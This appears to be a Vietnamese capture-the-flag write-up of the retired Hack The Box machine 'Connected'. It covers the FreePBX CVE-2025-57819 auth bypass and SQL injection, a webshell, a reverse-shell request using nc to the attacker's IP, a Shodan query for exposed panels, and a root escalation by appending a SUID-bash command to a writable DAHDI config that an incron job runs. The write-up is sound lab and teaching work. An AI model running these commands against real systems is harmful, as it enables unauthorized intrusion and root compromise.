# Connected

- **Loại:** Machine
- **OS:** Linux
- **Độ khó:** Easy
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap + Nuclei (Phát hiện FreePBX / CVE-2025-57819)` → `Auth Bypass + SQLi (/admin/ajax.php)` → `Webshell & Reverse Shell (user asterisk)` → `LinPEAS (Phát hiện incron + DAHDI /etc/dahdi/init.conf writable)` → `Tạo SUID bash & kích hoạt incron` → `Root Shell`

---

# 1. Tổng quan lỗ hổng CVE-2025-57819

## 1.1 Mô tả

- **CVE-2025-57819** là lỗ hổng nghiêm trọng ảnh hưởng đến hệ thống tổng đài mã nguồn mở **Sangoma FreePBX**, bắt nguồn từ việc kiểm tra xác thực và tiền xử lý dữ liệu đầu vào (input sanitization) không đầy đủ trong các endpoint AJAX/quản trị.
- **Phiên bản ảnh hưởng:**
  - Module `endpoint` trên Sangoma FreePBX 15: trước `15.0.66` (đã vá từ `15.0.66`).
  - Module `endpoint` trên Sangoma FreePBX 16: trước `16.0.89` (đã vá từ `16.0.89`).
  - Module `endpoint` trên Sangoma FreePBX 17: trước `17.0.3` (đã vá từ `17.0.3`).

## 1.2 Cơ chế khai thác

- **Điều kiện khai thác:** Giao diện quản trị web (`FreePBX Administration`) có thể truy cập được, không có WAF/ACL chặn ký tự đặc biệt và không yêu cầu xác thực.
- **Entry Point & Cơ chế kích hoạt (`/admin/ajax.php`):**
  - **Auth Bypass:** Tệp `admin/libraries/BMO/Ajax.class.php` tự động nạp namespace module nội bộ (`module=FreePBX\modules\endpoint\ajax`) và thực thi trước khi kiểm tra phiên đăng nhập quản trị viên.
  - **Injection Point:** Các tham số `brand`, `template`, `model` được đưa trực tiếp vào câu lệnh SQL mà không dùng Prepared Statements, cho phép kích hoạt Time-based hoặc Error-based SQLi chưa xác thực vào MySQL/MariaDB.

## 1.3 PoC & Ghi chú kiểm chứng

![step-01](images/step-01.png)

- Query Shodan tham khảo: `http.title:"FreePBX Administration"`

![step-02](images/step-02.png)

![step-03](images/step-03.png)

![step-04](images/step-04.png)

---

# 2. Thực hành Lab Connected (HTB)

## 2.1 Reconnaissance

### 2.1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu:

```bash
sudo nmap -sV -sC -oA nmap 10.129.245.100
```

![step-05](images/step-05.png)

### 2.1.2 Phân tích Web

Truy cập trang web và kiểm tra mã nguồn (Source Code) để xác định chính xác phiên bản phần mềm FreePBX:

![step-06](images/step-06.png)

### 2.1.3 Quét lỗ hổng với Nuclei

Chạy `nuclei` để rà soát template CVE tương ứng:

```bash
nuclei -u https://connected.htb
```

![step-07](images/step-07.png)

## 2.2 Exploit

### 2.2.1 Khai thác CVE-2025-57819

Lợi dụng lỗ hổng CVE-2025-57819 để ghi webshell lên máy mục tiêu:

![step-08](images/step-08.png)

![step-09](images/step-09.png)

![step-10](images/step-10.png)

### 2.2.2 Reverse Shell

Gửi yêu cầu tới webshell vừa tạo để mở reverse shell về máy Kali:

```http
GET /this-is-an-ioc-not-actually-watchTowr-zo6zy3vob3.php?cmd=nc+-c+sh+10.10.14.216+4444 HTTP/1.1
```

![step-11](images/step-11.png)

![step-12](images/step-12.png)

## 2.3 Privilege Escalation

### 2.3.1 Thu thập thông tin với LinPEAS

Tải và chạy `LinPEAS` để tìm kiếm cấu hình sai phân quyền:

![step-13](images/step-13.png)

![step-14](images/step-14.png)

![step-15](images/step-15.png)

### 2.3.2 Phân tích cấu hình Incron & DAHDI

Kiểm tra các tác vụ `incron` được cấu hình trên hệ thống:

```bash
cat /etc/incron.d/*
```

<!-- Missing image: Pasted image 20261111101433.png -->

Script `/usr/sbin/sysadmin_dahdi_restart` gọi lệnh `/etc/init.d/dahdi restart`, trong đó có nạp (source) tệp `/etc/dahdi/init.conf`. Tệp `init.conf` lại có quyền ghi đối với user `asterisk`.

### 2.3.3 Chèn payload tạo SUID bash & Kích hoạt Incron

Chèn lệnh tạo bản sao `/bin/bash` có quyền SUID root vào `/etc/dahdi/init.conf`:

```bash
echo 'install -m 4755 /bin/bash /home/asterisk/pwn1' >> /etc/dahdi/init.conf
```

Kích hoạt tác vụ `incron` để hệ thống thực thi script với quyền `root`, sau đó lấy root shell:

```bash
touch /var/spool/asterisk/sysadmin/dahdi_restart
ls -la /home/asterisk/pwn1
/home/asterisk/pwn1 -p
id
whoami
```

![step-16](images/step-16.png)
